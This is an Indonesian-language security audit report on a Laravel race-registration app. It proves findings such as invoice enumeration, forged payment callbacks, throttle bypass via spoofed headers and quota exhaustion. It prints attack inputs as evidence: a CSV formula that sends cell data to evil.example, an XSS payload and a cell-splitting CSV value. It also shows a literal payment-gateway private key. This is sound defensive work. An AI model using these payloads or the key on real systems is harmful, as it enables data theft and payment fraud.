# Laporan Audit Tahap 2 — regrun

## Ringkasan

Laravel 13.34.0, PHP 8.5. Suite bawaan tetap **63 lulus / 343 assertion**; kode aplikasi tidak diubah. Semua bukti di bawah berasal dari eksekusi:

- Tes PHPUnit sementara di `/tmp/regrun-audit/AuditStage2Test.php` dan `AuditXssTest.php`, di luar repo dan memakai SQLite in-memory dari `phpunit.xml`. Jalankan dengan `~/php/bin/php vendor/bin/phpunit /tmp/regrun-audit/AuditStage2Test.php`. Semua panggilan HTTP keluar dipalsukan (`Http::fake` + `preventStrayRequests`).
- Uji konkurensi memakai server PHP sungguhan dengan 8 worker (`PHP_CLI_SERVER_WORKERS=8 php -S`). Server memakai DB SQLite terpisah (`/tmp/regrun-audit/race.sqlite`) dan `APP_ENV=testing`, jadi email tidak benar-benar terkirim. Skrip: `race.sh` dan `quota_race.sh`.

**Sejak tahap 1:** perbaikan seeder dan form login bekerja. Throttle login hanya **bekerja sebagian**: blokir ke-6 jalan, tetapi reset setelah login berhasil tidak jalan, dan throttle bisa dilewati dengan memalsukan `X-Forwarded-For`.

**Masih terbuka dan kini terbukti dengan eksekusi:** temuan 1 (callback lintas event, termasuk kunci legacy dari repo di mode produksi), 3 (invoice publik), 4 (role tidak dipakai), 6 (race callback), 7 (formula CSV), 9 (simulate-pay di luar `APP_ENV=production`), dan 10 (injeksi elemen di checkout). Temuan 8 tidak diuji karena memerlukan panggilan ke layanan luar, dan kodenya belum berubah.

**Temuan baru paling serius:** satu permintaan anonim dapat menghabiskan seluruh kuota. Pada event gratis kuota itu langsung habis permanen.

## Verifikasi perbaikan

| Perbaikan | Hasil | Bukti |
|---|---|---|
| Seeder tidak menimpa password admin (`DatabaseSeeder.php:21–31`) | **Bekerja** | Password diganti → `db:seed --force` → `users setelah seed ulang: 1`, `Hash::check('password') = false`, `Hash::check('rahasia-baru-123') = true` |
| Form login tanpa kredensial (`admin/login.blade.php`) | **Bekerja** | `GET /admin/login`: `admin@regrun.test di HTML: false`, `value="password" di HTML: false` |
| Throttle 5/menit + reset setelah berhasil | **Sebagian.** Blokir ke-6 jalan; **reset tidak bekerja**; bisa dilewati (temuan baru 2) | lihat di bawah |

**Reset throttle tidak pernah mengenai kunci yang benar.** `ThrottleRequests` menyimpan limiter bernama dengan kunci `md5($limiterName.$limit->key)` (`vendor/.../ThrottleRequests.php:134`). `ResetLoginThrottle.php:28` justru menghapus `email|ip` mentah.

```
[AUDIT] 6 percobaan salah: 302,302,302,302,302,429
[AUDIT] RateLimiter::attempts(kunci yang dihapus listener) = 0
[AUDIT] RateLimiter::attempts(md5("admin-login".kunci)) = 5
[AUDIT] 4 salah, 1 benar, logout, lalu login benar lagi: 302,302,302,302,302(login-ok->/admin/dashboard),429
```

`php artisan event:list` menunjukkan listener **terdaftar** (`Login ⇂ ResetLoginThrottle@handle`). Listener itu berjalan, tetapi tidak berefek. Dampaknya hanya pada kenyamanan admin, bukan keamanan. Perbaikan: `RateLimiter::clear(md5('admin-login'.$email.'|'.$ip))`, atau hitung kegagalan saja di controller dengan `RateLimiter::hit()`/`clear()` memakai kunci yang sama. Ketiga perbaikan ini **belum memiliki tes regresi** di `tests/`.

## Pembuktian temuan tahap 1 yang masih terbuka

**#3 Invoice enumeration — terbukti.** Tiga transaksi dibuat lewat alur pendaftaran penuh lalu dibuka tanpa login:

```
[AUDIT] INV-20261208-BL5N0 status=PAID http=200 emailPembeli=true kontakDarurat=true tiket=true
[AUDIT] INV-20261208-CSJRL status=PAID http=200 emailPembeli=true kontakDarurat=true tiket=true
[AUDIT] INV-20261208-JFYMZ status=PAID http=200 emailPembeli=true kontakDarurat=true tiket=true
[AUDIT] invoice tidak ada: http=404
```

Tebakan benar dan salah dapat dibedakan (200 lawan 404). Sufiks hanya **5 karakter**, dibuat dengan `strtoupper(Str::random(5))`. `Str::random` mengambil dari 62 simbol secara seragam; setelah huruf kecil dan besar digabung oleh `strtoupper`, hasilnya **tidak seragam**. Dari 200.000 sampel (1 juta karakter):

```
[AUDIT] alfabet terpakai: 36 simbol: 0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ
[AUDIT] frekuensi rata-rata per huruf: 0.0322, per digit: 0.0162 (seragam = 0.0278)
[AUDIT] entropi empiris: 5.116 bit/karakter -> 25.58 bit untuk 5 karakter (maks seragam 36^5 = 25.85 bit)
```

Peluang huruf 2/62, peluang digit 1/62. Entropi efektif ≈ **25,6 bit per tanggal**, dan tanggalnya dapat ditebak. Tidak ada throttle pada `GET /order/{invoice}`. Throttle IP lain pun dapat dilewati (temuan baru 2).

**#1 Callback lintas event — terbukti.** Kondisi uji: mode produksi, kunci global produksi diset, event A punya kunci sendiri, dan transaksi milik event B yang memakai kunci global:

```
[AUDIT] mode aktif: production
[AUDIT] kunci event A -> transaksi event B: http=200 status=PAID
[AUDIT] kunci legacy dari repo (seeder) di mode produksi: http=200 status=PAID
```

Baris kedua lebih parah dari dugaan tahap 1. Di mode produksi, kunci alternatif adalah `tripay_sandbox_private_key ?: tripay_private_key` (`TripayService.php:356–358`). Seeder **selalu** menulis `tripay_private_key` = kunci legacy literal (`DatabaseSeeder.php:124`). Halaman settings juga menampilkan kunci itu sebagai nilai default field sandbox (`AdminController.php:973`). Akibatnya, siapa pun yang membaca repo dapat menandatangani callback `PAID` untuk invoice produksi mana pun. Payload uji memakai `total_amount: 1` dan tetap diterima. Syaratnya hanya satu: `tripay_sandbox_private_key` kosong atau berisi kunci legacy. **Perlu diperiksa** di DB produksi.

**#4 Role tidak dipakai — terbukti.**

```
$ php artisan route:list --path=admin -v | grep "⇂" | sort | uniq -c
     27  ⇂ auth
      1  ⇂ throttle:admin-login
     30  ⇂ web
$ grep -rnE "Gate::|->can\(|authorize\(|Policy|->role|'role'" app/ routes/ bootstrap/   → tidak ada pemakaian
$ ls app/Policies   → tidak ada
```

Satu-satunya jejak `role` hanyalah PHPDoc `User.php:18` dan default migrasi `'super_admin'`. Pengguna dengan `role=viewer`:

```
[AUDIT] role=viewer GET /admin/dashboard: 200
[AUDIT] role=viewer GET /admin/participants/export: 200
[AUDIT] role=viewer POST mark-paid -> status transaksi: PAID
[AUDIT] role=viewer POST settings -> tripay_prod_private_key: diganti-oleh-viewer
```

**#6 Callback paralel — terbukti.** Callback `PAID` yang sama dikirim **berurutan** dua kali dan aman: `email tiket: 1, sold_count=1`. Untuk uji **paralel**, 8 callback identik ditembakkan bersamaan per invoice, untuk 10 invoice:

```
kategori: sold=11 reserved=-1 (harusnya sold=10 reserved=0)
INV-RACE-2 status=PAID email_tiket=2 email_invoice=2
(9 invoice lain: email_tiket=1 email_invoice=1)
```

Satu dari sepuluh invoice terproses dua kali, padahal SQLite menyerialkan penulisan. Di MySQL produksi celahnya lebih lebar. Peserta **tidak** mendapat dua tiket berbeda: tiket yang sama dikirim dua kali. Yang rusak adalah counter kuota, dan Meta CAPI `Purchase` ikut terkirim ganda.

**#7 CSV formula — terbukti**, ditambah masalah escape (temuan baru 6):

```
[AUDIT] baris CSV: TKT-YPCNT8,5K0001,"PELARI 1","=HYPERLINK(""http://evil.example/?d=""&E2,""klik"")",...
```

**#9 simulate-pay — terbukti dan diperluas** (temuan baru 5). **#10 Checkout — terbukti**: `full_name = "><img src=x onerror=alert(1)>` lalu HTML step 3 di-parse dengan `DOMDocument` menghasilkan `elemen <img> dengan onerror hasil parsing DOM: ["alert(1)"]`.

## Temuan baru

### 1. Satu permintaan anonim dapat menghabiskan seluruh kuota — BAHAYA: tinggi (event gratis), sedang (berbayar)

- Berkas: `RegistrationController.php:83` (`'tickets' => 'required|array'`, tanpa batas), `:106` (`$qty = (int) $qty`), `:364–370`, `:397–399`. Tidak ada scheduler atau command yang mengedarkan transaksi `UNPAID` kedaluwarsa (`routes/console.php` hanya berisi `inspire`).
- Cara dibuktikan: alur pendaftaran normal dengan `tickets[cat]=150` dan 150 data peserta dalam satu sesi.
  ```
  [AUDIT] 1 permintaan, qty=150: trx=INV-20261208-BCEB6 status=UNPAID reserved=150 sisa=0 expires_at=2026-12-08 15:05:09
  [AUDIT] event gratis, 1 permintaan qty=150: status=PAID sold=150 sisa=0 peserta=150
  ```
- Dampak: event berbayar dapat dikunci penuh selama jendela Tripay (120 menit), lalu diulang. Jika callback `EXPIRED` tidak pernah tiba (misalnya `callback_url` kosong atau signature tidak cocok), reservasi tertahan selamanya. Pada event gratis, seluruh kuota langsung `PAID` atas nama data palsu dan harus dibersihkan manual. Throttle 20/menit pada `/register/pay` tidak membantu karena satu permintaan sudah cukup, dan throttle itu pun bisa dilewati (temuan 2).
- Perbaikan: batasi jumlah tiket per transaksi dan per kategori (`max:` pada `tickets.*`). Validasi `count(participants) === totalQuantity`. Tambahkan job terjadwal yang mengubah `UNPAID` lewat `expires_at` menjadi `EXPIRED` dan melepas reservasi secara atomik. Untuk event gratis, pertimbangkan verifikasi email sebelum status `PAID` serta batas per email/NIK.

### 2. IP klien dapat dipalsukan sehingga semua throttle bisa dilewati — BAHAYA: sedang

- Berkas: `bootstrap/app.php:16` (`trustProxies(at: '*')`). Berdampak pada `throttle:admin-login`, `throttle:20,1` (bayar), `throttle:15,1` (simulasi), `throttle:60,1` (callback), dan kolom `ip_address` di `payment_logs`/`transactions`.
- Cara dibuktikan:
  ```
  [AUDIT] IP asli, 6 percobaan: 302,302,302,302,302,429
  [AUDIT] X-Forwarded-For berganti, 30 percobaan: {"302":30}
  ```
  Resolusi IP diuji di balik proxy yang **menambahkan** header (pola nginx `$proxy_add_x_forwarded_for`):
  ```
  REMOTE_ADDR=203.0.113.10 XFF="198.51.100.7"         -> ip()=198.51.100.7
  REMOTE_ADDR=127.0.0.1    XFF="6.6.6.6, 203.0.113.10" -> ip()=6.6.6.6
  ```
  Karena seluruh rantai dipercaya, nilai paling kiri yang dikirim penyerang dipakai. Celah ini tetap ada walaupun reverse proxy berperilaku benar.
- Dampak: brute force password admin tanpa batas efektif (kuncinya `email|ip`), spam pendaftaran untuk temuan 1, dan log IP yang dapat dipalsukan.
- Perbaikan: isi `trustProxies(at: [...])` hanya dengan IP proxy yang nyata (misalnya `127.0.0.1` atau rentang Cloudflare). Tambahkan limiter login per email saja, terlepas dari IP, misalnya 20/jam, di samping limiter per email+IP.

### 3. Callback `PAID` setelah `EXPIRED`/`FAILED` mengurangi reservasi dua kali — BAHAYA: sedang

- Berkas: `TripayCallbackController.php:72–84` (hanya memeriksa `!== 'PAID'`), `AdminController.php:252–262` (pola sama), `RegistrationController.php:524–529` (jalur gagal melepas reservasi).
- Cara dibuktikan:
  ```
  [AUDIT] setelah daftar: quota=500 sold=0 reserved=2 sisa=498
  [AUDIT] setelah EXPIRED: status=EXPIRED sold=0 reserved=0 sisa=500
  [AUDIT] setelah PAID terlambat: status=PAID sold=2 reserved=-2 sisa=500
  [AUDIT] FAILED lalu mark-paid admin: status=PAID sold=1 reserved=-1
  ```
- Dampak: `remaining_quota` menjadi terlalu besar, sehingga terjadi **oversell** sebanyak jumlah tiket. Skenario nyata: pembayaran tepat di batas kedaluwarsa, callback tiba tidak berurutan, timeout saat membuat transaksi Tripay padahal transaksinya tercipta, atau pelunasan manual oleh admin. Kolom `reserved_count` bertipe `unsignedInteger`. Di MySQL strict, `decrement` di bawah nol **diduga** menimbulkan error *out of range* setelah status sudah `PAID`, sehingga BIB dan email tidak terbit dan retry Tripay ikut terlewati. Ini **tidak dieksekusi** karena MySQL tidak tersedia di mesin ini.
- Perbaikan: transisi status eksplisit di dalam `DB::transaction` dengan `lockForUpdate` pada transaksi. Kurangi `reserved_count` hanya bila status sebelumnya `UNPAID`. Untuk `EXPIRED/FAILED → PAID`, tambah `sold_count` tanpa mengurangi reservasi, dan periksa sisa kuota terlebih dahulu.

### 4. `db:seed` ulang masih menimpa kredensial pembayaran/email serta harga dan kuota — BAHAYA: sedang

- Berkas: `DatabaseSeeder.php:113–117` (`TicketCategory::updateOrCreate`), `:121–133` (`SystemSetting::set` = `updateOrCreate`). Panduan deploy menyuruh `db:seed --force`.
- Cara dibuktikan:
  ```
  [AUDIT] setelah db:seed ulang: mailketing_api_token diganti seeder = true, tripay_private_key = yNQJm-Ozybz-wRDDa-ncqiY-PZ280, tripay_sandbox = 1
  [AUDIT] kategori 5K: price 175000.00, quota 500 (sebelumnya 999999 / 7)
  ```
- Dampak: perbaikan `e95ca39` hanya melindungi password admin. Seed ulang mengembalikan token Mailketing yang dikonfigurasi admin ke token literal di repo, menanam ulang kunci Tripay legacy yang diterima sebagai kunci alternatif di produksi (lihat #1), dan mengembalikan `tripay_sandbox=1`, sehingga mode menjadi sandbox bila `tripay_mode` belum pernah disimpan (temuan 5). Harga dan kuota kategori demo juga ikut dikembalikan.
- Perbaikan: gunakan `firstOrCreate` untuk setting. Pisahkan seeder demo (event, kategori, kredensial) dari seeder produksi, dan jangan seed rahasia sama sekali.

### 5. Mode Tripay gagal-terbuka: `TRIPAY_SANDBOX` diabaikan setelah seed, `TRIPAY_MODE` tidak ada — BAHAYA: sedang

- Berkas: `TripayService.php:28–35`, `config/services.php:42`, `OrderController.php:60`, `DatabaseSeeder.php:125`.
- Cara dibuktikan:
  ```
  [AUDIT] TRIPAY_SANDBOX=false, setelah db:seed (tripay_sandbox=1), tanpa tripay_mode -> mode: sandbox
  [AUDIT] config tripay.sandbox='off' (tanpa setting DB) -> mode: sandbox
  [AUDIT] config tripay.sandbox='no' (tanpa setting DB) -> mode: sandbox
  [AUDIT] config tripay.sandbox='production' (tanpa setting DB) -> mode: sandbox
  [AUDIT] config("services.tripay.mode") = NULL
  ```
  Matriks `POST /order/{invoice}/simulate-pay` dengan controller dibuat ulang per kasus:
  ```
  APP_ENV=production  tripay_mode=apa pun          -> http 403, status UNPAID
  APP_ENV=prod|staging|local  tripay_mode='sandbox' -> http 302, status PAID
  APP_ENV=prod|staging|local  tripay_mode=NULL      -> http 302, status PAID   (default setelah seed)
  APP_ENV=prod|staging|local  tripay_mode='production'/'Production' -> http 403
  ```
- Dampak: variabel `TRIPAY_MODE` **tidak dibaca di mana pun**, jadi menyetelnya tidak berpengaruh. `TRIPAY_SANDBOX=false` kalah oleh setting DB hasil seeder. Guard simulasi bergantung pada string persis `production`. Jika server memakai `APP_ENV=prod` atau `staging`, atau masih `local` dari `.env.example`, dan admin belum pernah menyimpan mode produksi, **siapa pun yang mengetahui invoice dapat melunasinya tanpa membayar**. Satu hal yang aman: `tripay_mode` selain `sandbox`, termasuk salah ketik `Production`, diperlakukan sebagai produksi.
- Perbaikan: aktifkan simulasi hanya dengan allowlist `app()->environment(['local', 'testing'])` **dan** flag eksplisit, misalnya `TRIPAY_ALLOW_SIMULATION=true`. Jangan daftarkan rutenya di luar lingkungan tersebut. Default mode harus produksi; validasi nilai env (`filter_var(..., FILTER_VALIDATE_BOOL)`) dan gagal-tertutup bila nilainya tidak dikenal.

### 6. Ekspor CSV: escape `\` menggeser kolom; tanpa filter, semua event tercampur — BAHAYA: rendah

- Berkas: `AdminController.php:459–524` (`fputcsv(..., '\\')`), `RegistrationController.php:461–462` (`running_club`/`medical_notes` tanpa validasi).
- Cara dibuktikan: `running_club = Klub\",=1+1,"`
  ```
  [AUDIT] kolom header=19, kolom baris (parser RFC4180)=20
  [AUDIT] kolom Komunitas menurut parser RFC4180: ["Klub\\","=1+1","\",Belum Diambil\""]
  [AUDIT] header CSV memuat kolom event? false
  [AUDIT] export dengan event_id event lain (kosong) -> baris: 0; tanpa event_id -> baris: 1
  ```
- Dampak: dengan escape `\`, PHP tidak menggandakan `"` setelah `\`. Spreadsheet yang mengikuti RFC 4180 (Excel, Sheets) memecah sel, sehingga peserta dapat menyisipkan sel baru, termasuk sel formula yang tidak berada di awal field, dan menggeser kolom. Ini memperluas #7: menetralkan awalan per field saja tidak cukup. Ekspor tanpa `event_id` menggabungkan peserta semua event tanpa kolom event. Filter `event_id` sendiri bekerja (0 baris untuk event lain).
- Perbaikan: `fputcsv($h, $row, ',', '"', '')` (escape kosong, PHP ≥ 7.4). Netralkan awalan `= + - @ \t \r` per sel. Tambahkan kolom event dan wajibkan filter event. Validasi `running_club`/`medical_notes` (`nullable|string|max:…`).

### 7. Harga early bird terkunci di sesi setelah periodenya berakhir — BAHAYA: rendah

- Berkas: `RegistrationController.php:125` (harga disimpan ke sesi di langkah 1), `:354` (langkah bayar memakai harga sesi, bukan harga dari kategori yang sudah di-lock).
- Cara dibuktikan: early bird berakhir 5 menit lagi, langkah 1–2 dikerjakan, lalu `travel(90 menit)` dan bayar:
  ```
  [AUDIT] harga sekarang (early bird sudah habis): 300000
  [AUDIT] subtotal tersimpan / amount ke Tripay: 100000.00 / 100000
  ```
- Dampak: harga early bird tetap berlaku selama sesi hidup. Sesi diperpanjang oleh aktivitas, dan `SESSION_LIFETIME=120`.
- Perbaikan: hitung ulang `current_price` dari `$category` yang sudah di-`lockForUpdate` di `processPayment`. Tampilkan perubahan harga sebelum pembuatan transaksi Tripay.

## Diuji, tidak terbukti bermasalah

- **Race kuota saat mendaftar.** Kategori gratis berkuota 5 diuji dengan 20 klien yang menembak `/register/pay` bersamaan (8 worker): `quota=5 sold=5 reserved=0 peserta=5`. Lima berhasil, 11 ditolak dengan *kuota tidak mencukupi*, dan 4 gagal karena `database is locked` lalu dikembalikan dengan pesan error. **Tidak ada oversell.** Di MySQL, `lockForUpdate` di dalam `DB::transaction` (`RegistrationController.php:326–347`) menyerialkan baris kategori. Kondisi ini dibaca dari kode, tidak dieksekusi di MySQL. Celah kuota yang nyata ada pada callback (#6, temuan baru 3) dan pada jumlah tiket tanpa batas (temuan baru 1).
- **Callback duplikat berurutan** diabaikan dengan benar (`email tiket: 1`).
- **Nominal ke Tripay** sama dengan subtotal server, termasuk biaya jersey: `harga kategori=145000, subtotal DB=315000.00, amount ke Tripay=315000, jumlah order_items=315000` (2 × 145.000 + 25.000). Pengguna tidak dapat mengubah harga lewat request; satu-satunya manipulasi adalah harga basi dari sesi (temuan baru 7). Callback **tidak** memverifikasi `total_amount` (`callback PAID dengan total_amount=1 -> status PAID`), tetapi ini sudah tercakup di #1. Dengan signature Tripay yang sah, nominal tidak dapat diubah pihak luar.

## Temuan tahap 1 yang terbantah

Tidak ada temuan yang terbantah. Beberapa koreksi:

- **#6:** "e-ticket ganda" yang dikirim adalah tiket **yang sama** (kode tiket sama) dikirim dua kali, bukan dua tiket sah. Duplikasi berurutan aman; hanya paralel yang rusak.
- **#3:** angka 36^5 adalah batas atas. Entropi terukur 25,58 bit karena distribusinya miring ke huruf (2/62 lawan 1/62).
- **#1:** penerimaan kunci legacy di produksi yang dulu "perlu diverifikasi" kini terbukti di level aplikasi. Yang masih perlu diperiksa hanya isi `tripay_sandbox_private_key` di DB produksi.
- **#5 dan #2:** sudah diperbaiki (lihat verifikasi), kecuali catatan reset dan spoofing IP di atas.
- **#8:** tidak diuji karena memerlukan panggilan ke layanan luar. Default literal masih ada di `config/services.php:39–48` dan `MailketingService.php:26`.

## Sisa risiko yang diterima

- **Satu peran admin global.** Dapat diterima jika memang hanya satu operator dan tabel `users` berisi satu baris. Setiap baris tambahan otomatis menjadi superadmin, termasuk karena default migrasi `role = super_admin`.
- **Ekspor CSV berisi PII lengkap** (NIK, HP, kontak darurat, catatan medis). Ini kebutuhan operasional panitia; risikonya bergantung pada kontrol akses admin.
- **QR tiket berisi kode tiket** (`TKT-` + 6 karakter). Dirancang untuk dipindai panitia; keabsahan bergantung pada pemeriksaan identitas saat pengambilan racepack.
- **Keterbatasan uji.** Konkurensi diuji di SQLite, bukan MySQL produksi. Konfigurasi proxy, isi DB, dan `.env` produksi tidak diakses.
- **Catatan kebersihan tes.** `RegistrationAndRecapTest` menjalankan `createTransaction` tanpa `Http::fake`, sehingga suite bawaan mencoba menghubungi API sandbox Tripay sungguhan dengan kunci legacy sebelum jatuh ke mock.
